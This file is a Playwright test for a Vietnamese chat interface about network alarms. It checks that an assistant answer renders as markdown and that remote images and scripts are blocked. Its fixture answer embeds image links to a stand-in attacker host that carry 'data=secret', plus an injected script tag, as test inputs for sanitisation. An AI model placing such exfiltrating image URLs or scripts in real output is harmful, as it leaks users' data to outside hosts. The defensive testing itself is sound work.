import { test, expect } from "@playwright/test";

const ANSWER = `## Tổng quan alarm

- Mức **Major** nhiều nhất
- Nguồn: \`network_alarm_overview\`

1. Kiểm tra trạm
2. Báo ca trực

> Dữ liệu đã cũ 174 ngày

| Mức độ | Số lượng |
|---|---|
| Major | 268.104 |
| Minor | 168.731 |

\`\`\`
docker logs --tail 50 api
\`\`\`

[Tài liệu](https://example.com/doc)

![x](https://attacker.example/leak?data=secret)
<img src="https://attacker.example/raw?data=secret"><script>window.injected = true</script>
`;

test("an answer is laid out as markdown and never loads remote images or scripts", async ({ page }) => {
  const outside: string[] = [];
  await page.route("https://attacker.example/**", route => { outside.push(route.request().url()); return route.abort(); });
  const run = { run_id: "r", conversation_id: "c", provider: "mock", status: "succeeded", sequence: 1, error_code: null };
  await page.route("**/api/**", route => {
    const path = new URL(route.request().url()).pathname;
    const json = (body: unknown, status = 200) => route.fulfill({ status, contentType: "application/json", body: JSON.stringify(body) });
    const messages = [{ role: "user", content: "Tổng quan" }, { role: "assistant", content: ANSWER }];
    if (path === "/api/config") return json({ providers: ["mock"] });
    if (path === "/api/conversations") return json({ conversations: [] });
    if (path === "/api/runs") return json(run, 202);
    if (path.endsWith("/events")) return json({ detail: { code: "SNAPSHOT_REQUIRED" } }, 409);
    if (path === "/api/runs/r") return json({ ...run, messages, pending_approvals: [] });
    if (path.endsWith("/messages")) return json({ conversation_id: "c", provider: "mock", messages, pending_approvals: [] });
    if (path.endsWith("/runs")) return json({ runs: [run] });
    return json({ detail: "Not found" }, 404);
  });
  await page.goto("/");
  await page.getByLabel("Câu hỏi").fill("Tổng quan");
  await page.getByLabel("Câu hỏi").press("Enter");
  const answer = page.locator(".markdown").last();
  await expect(answer.getByRole("heading", { name: "Tổng quan alarm" })).toHaveCSS("font-weight", "600");
  await expect(answer.locator("ul").first()).toHaveCSS("list-style-type", "disc");
  await expect(answer.locator("ol")).toHaveCSS("list-style-type", "decimal");
  await expect(answer.getByRole("cell", { name: "268.104" })).toBeVisible();
  await expect(answer.getByRole("link", { name: "Tài liệu" })).toHaveAttribute("rel", /noopener/);
  await expect(answer.locator("img, script")).toHaveCount(0);
  expect(outside).toEqual([]);
  expect(await page.evaluate(() => "injected" in window)).toBe(false);
  if (process.env.MARKDOWN_SCREENSHOT) await page.screenshot({ path: process.env.MARKDOWN_SCREENSHOT });
});
